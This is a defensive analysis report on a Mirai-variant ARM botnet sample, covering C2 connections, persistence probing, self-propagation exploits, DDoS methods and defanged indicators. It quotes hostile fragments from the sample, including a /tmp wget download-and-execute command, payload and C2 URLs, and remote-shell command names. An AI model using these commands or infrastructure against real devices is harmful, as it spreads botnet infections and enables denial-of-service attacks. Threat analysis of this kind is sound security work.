---
title: "Malware Sample Analysis: Mirai (ELF · elf · 5cecb8ca)"
published: 2026-11-28
draft: false
description: "Malicious (confidence medium): Mirai · botnet/dropper/backdoor · difficulty hard · dynamic sandbox + static decompilation"
tags: ["Mirai","botnet","dropper","backdoor","ELF"]
family: "Mirai"
behaviors: ["botnet","dropper","backdoor"]
formats: ["ELF"]
verdict: "恶意"
confidence: "中"
analysisMethod: "Dynamic sandbox analysis (Linux sample) + static decompilation"
category: "恶意样本日报"
lang: "en"
translationOf: "2026-11-28-Mirai-5cecb8ca"
---

> [!WARNING]
> **Verdict: malicious** · Family **Mirai** (doubtful) · Confidence **medium**
> 
> Aliases: Mirai.swag, Swag, ELF Mirai variant
> 
> 32-bit ARM static ELF botnet program: built-in self-propagation modules for 22 classes of IoT/Telnet vulnerabilities and 33 DDoS attack methods; plaintext C2 commands support remote shell, payload update and process cleanup; at runtime it repeatedly connects to the hardcoded C2, enumerates /proc process names and probes /etc/init.d and /etc/rc.local for persistence. The malicious nature is confirmed jointly by decompilation and runtime syscall tracing.

## At a glance

| Item | Content |
|:--|:--|
| Family | **Mirai** · Aliases Mirai.swag, Swag, ELF Mirai variant · _doubtful_ |
| Confidence | **Medium** |
| Behavior class | botnet · dropper · backdoor |
| Difficulty | hard |
| First seen | 2026-11-27 12:45:23 |
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Source | [MalwareBazaar](https://bazaar.abuse.ch/sample/5cecb8ca864cd613e25f8ee1b70d482c01a081252be2f99d8f3d1afaa877a52b/) |

## Attack chain

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="Attack chain overview" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">Repeatedly connects to hardcoded C2</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1095</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">Enumerates /proc process names</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1057</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">Probes init.d and rc.local</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1037.004</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="184" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">Impersonates kworker kernel thread</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1036.005</text>
<text x="613" y="188" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="234" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">Disables watchdog keepalive</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1562.001</text>
<text x="613" y="238" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
</svg>

## Sample identification

| Item | Value |
|:--|:--|
| SHA-256 | `5cecb8ca864cd613e25f8ee1b70d482c01a081252be2f99d8f3d1afaa877a52b` |
| MD5 | _not recorded_ |
| Size | 1,255,128 bytes (1.2 MB) |
| Type | ELF · `elf` |

## Behavior analysis

A total of **12** behaviors, each backed by evidence; **9** are statically obtainable and **3** were obtained through dynamic analysis.

### 1. Repeatedly connects to hardcoded C2

`T1095` · Confidence **high** · Dynamic

After startup it repeatedly connects over plaintext TCP to 77[.]239[.]124[.]181:9050 and retries in a loop after connection failure; in the isolated network the kernel returns ENETUNREACH, so no command session was established.

> **Evidence**: Syscall trace: socket(AF_INET,SOCK_STREAM) -> connect({sin_port=htons(9050), sin_addr=77.239.124[.]181}) = -1 ENETUNREACH (more than ten consecutive times); the string 77.239.124[.]181:9052 also appears in the payload download URL (off 993940).
> 
> **Source**: `ref:30dc6ec4a6` · `ref:ea154189f7` · `ref:15a2152f1c`

### 2. Enumerates /proc process names

`T1057` · Confidence **high** · Dynamic

Walks the comm files of each PID under /proc to read process names, used to discover and clean up same-family or competing processes — botnet self-protection.

> **Evidence**: Syscall trace: openat("/proc"), repeated openat/read "/proc/<pid>/comm" (reads init (isolated env), sh, sleep, detonate, etc.); strings /proc/%s/comm @ off 989280, /proc/%d/exe @ off 989300.
> 
> **Source**: `ref:30dc6ec4a6` · `ref:ea154189f7`

### 3. Probes init.d and rc.local

`T1037.004` · Confidence **high** · Dynamic

Attempts to write an autostart script into /etc/init.d and checks /etc/rc.local to achieve persistence across reboots; under a non-root environment the write permission is denied.

> **Evidence**: Syscall trace: access("/etc/init.d", W_OK) = -1 EACCES, access(".../etc/rc.local", F_OK) = -1 ENOENT; strings /etc/init.d/xs.main @ off 989328, /etc/rc.local @ off 989368, #!/bin/sh @ off 989348.
> 
> **Source**: `ref:30dc6ec4a6` · `ref:ea154189f7`

### 4. Impersonates kworker kernel thread

`T1036.005` · Confidence **high** · Static

Renames its own process to the form [kworker/0:<n>], disguising itself as a Linux kernel worker thread to evade manual inspection.

> **Evidence**: String "[kworker/0:%d]" @ off 989392; adjacent in the same region are /proc/self/exe @ off 989264 and /proc/%s/comm.
> 
> **Source**: `ref:ea154189f7` · `ref:e4aaa38018`

### 5. Disables watchdog keepalive

`T1562.001` · Confidence **medium** · Static

Locates and terminates the system watchdog daemon and manipulates the /dev/watchdog device to prevent a device reboot from terminating the sample, enabling long-term residency.

> **Evidence**: Strings /dev/watchdog, /dev/watchdog0, /dev/watchdog1, /dev/misc/watchdog, /bin/sw_watchdog, /usr/sbin/watchdog, /usr/bin/watchdogd.
> 
> **Source**: `ref:15a2152f1c` · `ref:3c8506252c`

### 6. Vulnerability scanning self-propagation

`T1190` · Confidence **high** · Static

Built-in exploits for 22 classes of Telnet/SSH and IoT Web vulnerabilities (realtek, hikvision, goahead, mikrotik, netgear, D-Link HNAP, Shellshock, UPnP, etc.); on success it downloads and executes same-family payloads.

> **Evidence**: Command-table entries !selfrep telnet/telnet23/telnetmulti/ssh22/http/rtsp/adb/mikrotik/hikvision/goahead/multiport/webcve/shellshock/smb/upnp/rdp/mysql/subnet/realtek; exploit strings /cgi-bin/luci, /goform/setUsbUnload, /setup.cgi?todo=syscmd, /hedwig.cgi, etc.
> 
> **Source**: `ref:ea154189f7` · `ref:12e9ddef6b` · `ref:0c65277877` · `ref:c539f4ae4e`

### 7. Launches 33 DDoS attack types

`T1498` · Confidence **high** · Static

Parses C2 text commands and starts the corresponding flood threads, covering SYN/ACK/SYNACK, UDP/UDP-raw/udpplain, TCP-raw, HTTP/HTTPS/TLS, HTTP/2, ICMP/GRE and other attack types.

> **Evidence**: Strings synack/udp-raw/udpplain/tcp-raw/sslflood/h2flood/xmas/psh/vse/ovh/slow, etc.; the attack thread implementation is at rva 0x139f4 (creates raw sockets, builds random packets and sends them in a loop).
> 
> **Source**: `ref:0c65277877` · `ref:c539f4ae4e` · `ref:04542c1692`

### 8. Abuses Discord API for flooding

`T1498.001` · Confidence **high** · Static

Provides a discord attack method: uses forged Bot tokens to request various /api/v9 endpoints (gateway, channels, webhooks, invites, etc.), attacking through API rate limiting and bandwidth consumption.

> **Evidence**: Strings /api/v9/gateway @ off 990196, /api/v9/webhooks @ off 990268, Authorization: Bot %08x.%s @ off 989541, X-RateLimit-Bucket: %08x; discord appears alongside flood-class methods in the command table.
> 
> **Source**: `ref:ea154189f7` · `ref:3c8506252c` · `ref:c539f4ae4e`

### 9. Remote commands and reverse shell

`T1059.004` · Confidence **high** · Static

Implements !shellcmd to execute arbitrary shell commands and return the output, and !openshell to establish an interactive shell, turning the controlled device into a remotely operable backdoor node.

> **Evidence**: Strings !openshell @ off 995892, !shellcmd @ off 995904, "%s 2>&1" (command output redirection); the command dispatch table is in the rva 0x1400 region.
> 
> **Source**: `ref:ea154189f7` · `ref:0c65277877` · `ref:c539f4ae4e`

### 10. Downloads and executes same-family payload

`T1105` · Confidence **high** · Static

After successful self-propagation, uses wget/curl to download swag.mips/mipsel/armv7l from 79[.]132[.]141[.]139:9052 or 77[.]239[.]124[.]181:9052 into /tmp, chmod 777 and executes it, choosing the variant by device architecture.

> **Evidence**: Strings cd /tmp;wget hxxp://%s/swag.mipsel -O m ..., 79.132.141[.]139:9052 @ off 1000227, download directory /tmp; the exploit string contains the fixed hxxp://79.132.141[.]139:9052/swag.mips.
> 
> **Source**: `ref:ea154189f7` · `ref:12e9ddef6b` · `ref:0c65277877`

### 11. Self-deletes its running file

`T1070.004` · Confidence **medium** · Static

Uses /proc/self/exe to locate and delete its own file on disk, leaving only the memory image, increasing the difficulty of forensics and static extraction.

> **Evidence**: Strings /proc/self/exe @ off 989264, /proc/%d/exe @ off 989300, /proc/self/cmdline @ off 999620; the process stays resident and does not exit during execution (terminated by timeout in isolation).
> 
> **Source**: `ref:ea154189f7` · `ref:c4a1e9aa43`

### 12. Plaintext heartbeat and remote update

`T1071` · Confidence **high** · Static

Uses plaintext ping/pong heartbeats to keep the session alive, supports !update to download and replace itself and !kill to stop attack tasks, and parses attack parameters such as host=/port=/conns=/usleep=.

> **Evidence**: Strings ping, "pong %s", !update @ off 995920, !kill @ off 995848; the dispatch table contains parameter keys host=/port=/conns=/usleep=/httpmode=.
> 
> **Source**: `ref:ea154189f7` · `ref:0c65277877` · `ref:c539f4ae4e`


## IOC (defanged)

### Network

:::caution
**Pending dynamic verification**: The addresses above were obtained from static analysis; no successful connection or session was observed under the analysis environment's network isolation, so the real C2's responses and delivered content remain unknown.
:::

| Type | Value | Port | Role | Evidence source | Dynamic observation |
|:--|:--|--:|:--|:--|:--|
| tcp | `77[.]239[.]124[.]181` | 9050 | c2 | static | ⏳ not observed |
| http | `hxxp://79[.]132[.]141[.]139:9052/swag.mips` | 9052 | download | static | ⏳ not observed |
| http | `hxxp://77[.]239[.]124[.]181:9052/swag[.]mips` | 9052 | download | static | ⏳ not observed |

### Host

**Dropped paths**

- `/etc/init.d/xs.main`
- `/etc/rc.local`
- `/tmp/m`
- `/tmp/x`
- `/tmp/telnet.sh`
- `/bin/sw_watchdog`
- `/dev/watchdog`
- `/dev/watchdog0`
- `/dev/watchdog1`

### Configuration

| Key | Value | Required | Evidence source |
|:--|:--|:--|:--|
| `c2_hosts` | `77[.]239[.]124[.]181` | yes | static |
| `c2_port` | `9050` | yes | static |
| `payload_hosts` | `79[.]132[.]141[.]139:9052, 77[.]239[.]124[.]181:9052` | yes | static |
| `encryption_algo` | `none (plaintext text protocol)` | no | static |
| `protocol` | `plaintext ping / pong %s heartbeat + space-separated commands` | no | static |
| `c2_commands` | `!shellcmd,!openshell,!update,!kill,!selfrep <module>` | no | static |
| `persist_path` | `/etc/init.d/xs.main` | no | static |
| `arch_tag` | `armv7l` | no | static |

## Common misjudgments

:::important
The following conclusions are **easy to misjudge**; please note this when citing this report.

- Do not judge it as an infostealer or account stealer solely based on Discord API-related strings: discord is one of the built-in DDoS attack methods, used to abuse API rate limiting and bandwidth, and no credential-stealing logic was found.
- Do not judge it as ransomware or an encryptor because the sample contains MD5/SHA-1/SHA-256 constants: these constants come from the statically linked base crypto library, and no file encryption behavior was found.
- Do not claim that it successfully reached out or established a C2 session: under the network-isolated environment all connect calls return ENETUNREACH, and no command traffic was observed.
- Do not claim that persistence files were successfully written: writes to /etc/init.d were denied under non-root privileges; only probing and attempts were observed.
- Do not analyze it as a Windows PE program: the sample is a 32-bit ARM EABI5 static ELF.
:::

## Analysis method and limitations

| Item | Content |
|:--|:--|
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Unpacking | No |

**Limitations and pending verification**

1. Network isolation prevented C2 session establishment: only repeated connect attempts to 77[.]239[.]124[.]181:9050 were captured (ENETUNREACH), and no real command or heartbeat packets were obtained.
2. Running as non-root, /etc/init.d write permission was denied and /etc/rc.local does not exist, so persistence drop files could not be observed.
3. The payloads swag.mips/swag.mipsel/swag.armv7l were not downloaded due to no network, so the stage-2 content and the drop chain are unknown.
4. The process did not exit on its own within the timeout threshold, so some delayed-trigger self-propagation or attack threads may not have been covered.
5. Botnet branch naming lacks multi-engine vendor or YARA corroboration, so the family sub-name remains uncertain.

## Evidence index

<details>
<summary>Expand 6 tool evidence items</summary>

| Evidence ID | Tool | Summary |
|:--|:--|:--|
| `ev-000001` | String extraction | String extraction (3946 ASCII items) and command/path/URL clues |
| `ev-000003` | Crypto constant identification | MD5/SHA-1/SHA-256 constants hit, belonging to the statically linked crypto library |
| `ev-000007` | decompile.ghidra | entry @ 0x13020 decompilation, confirming the glibc startup flow |
| `ev-000008` | decompile.ghidra | FUN_000139f4 @ 0x139f4: raw socket creation and packet loop (DDoS thread) |
| `ev-000010` | dyn.trace.strace | Isolated execution syscall trace: C2 connect attempts, /proc enumeration, persistence probing |
| `ev-000050` | emu.qemu | Cross-architecture user-mode execution, kept running until timeout (exit 137), no stdout |

</details>

---

_The sample in this report is not public; IOCs are defanged; for security research only._
